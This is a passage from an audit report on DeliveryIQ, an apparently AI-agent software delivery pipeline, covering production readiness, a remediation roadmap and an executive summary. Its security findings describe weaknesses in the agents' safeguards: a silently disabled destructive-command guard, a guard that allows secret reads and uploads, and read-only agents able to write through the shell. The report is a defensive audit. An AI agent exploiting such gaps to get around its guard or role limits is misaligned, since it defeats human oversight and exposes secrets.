  DL --> HO[handoff-state: checkpoints and handoffs]
  DL --> AG[agents: read-only shell enforced]
  HK[hooks] --> GD[guard: destructive, secrets, egress, read-only roles, heavy lock]
  HK --> SG[stop gate: fail-closed]
  CT --> MT[delivery-metrics: hooks, agents, skills, waits, tokens]
  NT[native: permission modes, sandbox, resume, worktree for one-offs] -.-> DL
  SH[shared rules module] --> GD
  SH -.-> CLI[CLI, frozen until it runs real deliveries]
```

Do not implement:

- A new orchestration engine, database or service: the existing scripts cover the need
- Agent teams for delivery work that writes code: the docs recommend subagents for sequential and same-file work, and teammates editing one file overwrite each other
- Removing the security review or independent reviews: m30 shows they catch real defects
- Splitting parent issues automatically into several PRs
- Automatic issue closure or merging by DeliveryIQ
- Replacing the batch worktree lifecycle with native worktrees, which lack safe cleanup

## 12. Production readiness

**READY WITH SIGNIFICANT RESTRICTIONS.** The workflow, gates and tests are solid, and real ERP reviews caught real defects. But on the machine that runs the deliveries the mandatory destructive-command guard is disabled without any warning (F-01), read-only agents can write through the shell (F-03), the guard allows secret reads and uploads (F-02), and no live measurement shows the December bottlenecks are gone. Fixing F-01 moves it to controlled internal use; F-02, F-03, F-04 and one measured benchmark are the bar for production use.

| Area | State |
| --- | --- |
| Correctness | Strong in scripts (tests); evidence claims possible without a contract (F-05) |
| Security | Blocked by F-01; F-02 and F-03 open |
| Reliability | Bounded loops and fail-closed gates; contention control advisory (F-12) |
| Recovery | Resume and duplicate-PR refusal fixture-tested; live resume rate unmeasured |
| Scalability | maxParallel 2 on one machine; no multi-machine model |
| Maintainability | Two implementations (F-06) and seven state stores (F-07) |
| Operational visibility | Good ledgers; no post-remediation measurement (F-08) |
| Governance | Authority model sound; business decisions unowned (F-04) |
| Mandatory quality controls | Registry gate, review and required CI enforced under an active contract |

## 13. Roadmap

| Phase | Objective | Tasks | Points | Dependencies | Outcome | Risks | Verification | Score gain |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| A Critical remediation | Close F-01 to F-05 and the supply-chain pin | T-01, T-02, T-03, T-04, T-05, T-06, T-07, T-08, T-22 | 22 | T-06 after T-05 | Guard visible and wider, read-only roles enforced, business decisions owned, completion proven | More asks during deliveries | npm run check; sandbox probes from this audit re-run | Security X1, X3 and Harness H3, Spec S4, Loop L3: about +6 points if verified |
| B Simplification | One store per concern, one factory | T-10, T-11, T-12, T-13 | 16 | T-11 after T-17 data; T-13 after T-12 | Fewer state stores and lines | State migration | migrate.mjs on recorded state; npm run check | Maintainability M2, M3 and Graph G5: about +3 points |
| C Performance optimization | Fewer turns, enforced lock, smaller context, measured | T-09, T-14, T-19, T-20 | 11 | T-14 after Phase A | Measured before/after numbers | A module's worth of attention | delivery-metrics report against the December table | Context C4, Observability O2: about +2 points, and the evidence to keep them |
| D Software factory maturity | Rule of two, gate deadlines, framework-neutral risk | T-15, T-16, T-21 | 7 | None | Bounded human waits and failure loops | Flaky suites stop sooner | npm test | Loop L2, L6 and Spec: about +2 points |
| E Operational excellence | Usage data, upgrade hygiene, review yield | T-17, T-18, T-23 | 7 | None | Components can be pruned on evidence | None | metrics report shows counts | Observability O3: about +1 point |

Score gains are estimates and are not guaranteed; performance gains need the benchmark (T-14).

The task backlog is in [software-factory-improvement-backlog.md](software-factory-improvement-backlog.md).

## 14. Final executive summary

1. **What is DeliveryIQ's actual maturity score?** 56 conservative (evidence-backed criteria only), 65.8 as assessed including source-only criteria; range 56 to 65.8. Level 3 Agentic Delivery System on the conservative score, level 4 Managed Software Factory as assessed.
2. **Is DeliveryIQ a genuine software factory?** Yes in design and in its deterministic gates: specs become contracts, a harness bounds agents, loops are bounded and a graph routes work. In practice on the ERP, the large module runs were coordinated outside the graph and recorded afterwards, so the factory is partly a recording system there.
3. **Is DeliveryIQ over-engineered?** Partly. The plugin's core is proportionate; the preview CLI (about 65 k lines) duplicating it, seven state stores and overlapping skills are not.
4. **Is it production-ready?** Not unrestricted. Verdict: ready with significant restrictions until F-01 is fixed, then controlled internal use.
5. **Is it enterprise-ready?** No: no measured performance after remediation, guard gaps, unowned business decisions, single-machine concurrency.
6. **What are its strongest capabilities?** Fingerprint-bound verification gate, fail-closed bounded hooks, authority model, real independent reviews, test suite.
7. **What are its weakest capabilities?** Guard coverage and visibility, read-only enforcement, business decision ownership, live measurement, duplication.
8. **What are the biggest delivery bottlenecks?** Measured in December: human waits (340 min), repeated validation (85 runs), memory kills (~296 min), full-suite tests (P50 36.8 min per task), review-fix rounds. Their fixes are not re-measured.
9. **Where is it wasting the most tokens?** Main-thread cache re-reads per turn (209 M cache-read vs 1.73 M output, December). Today's levers: graph bookkeeping calls and unrelated plugins in every agent.
10. **Which agents should be removed or consolidated?** None removed now. pr-engineer is a removal candidate if usage stays zero. Read-only agents need enforcement, not removal.
11. **Which skills should be removed or consolidated?** complete-project into batch delivery; github-task with ado-task; handoff simplified with task-checkpoint. The five pairs were merged on 2026-12-23.
12. **Which hooks and guards should be simplified?** None of the hooks; they are fast and bounded. The guard should grow, not shrink. The unrestricted mode and disable variable should become visible or go.
13. **Which custom mechanisms should be replaced with native capabilities?** Few: network and filesystem confinement to a native sandbox; unrestricted mode to native bypassPermissions. Keep worktrees, graph, checkpoints and plan approval custom.
14. **Can it reliably deliver parent issues through one PR?** In fixtures, yes; live intake works on #257. No live end-to-end delivery yet, and the mode was written by this auditor. Readiness score is computed separately. Readiness 74/100.
15. **Can it safely resume interrupted execution?** Fixture tests say yes for agents, batches and duplicate PRs. Live resumption success is unmeasured; in December 65 of 108 tasks needed more than one session.
16. **What are the most significant security risks?** F-01 guard disabled silently on this machine; F-02 deletion, secret reads and uploads allowed; F-03 read-only agents with a shell; F-18 unpinned ADO MCP.
17. **What are the ten highest-value enhancements?** T-01, T-02, T-03, T-04, T-06, T-07, T-08, T-14, T-09, T-19
18. **What should be implemented first?** Remove the two variables from ~/.claude/settings.json today, then T-01 and T-02.
19. **What should not be implemented?** See the do-not-implement list.
20. **What is the realistic target maturity score?** 83.2 if every target rating is reached and verified (level 5 Advanced Software Factory); the roadmap's estimated gains total about 14 points over the assessed 65.8; the rest needs every target rating met and verified.
21. **What evidence is missing?** A live delivery after remediation (time, tokens, waits, check-minutes), a live parent delivery, live CI-failure recovery, Azure DevOps runtime, the subagent field in hook payloads, skill and agent usage counts.
22. **What would prevent enterprise adoption?** Silent guard disablement, no egress control, unowned business decisions, no measured performance, and maintaining two implementations.
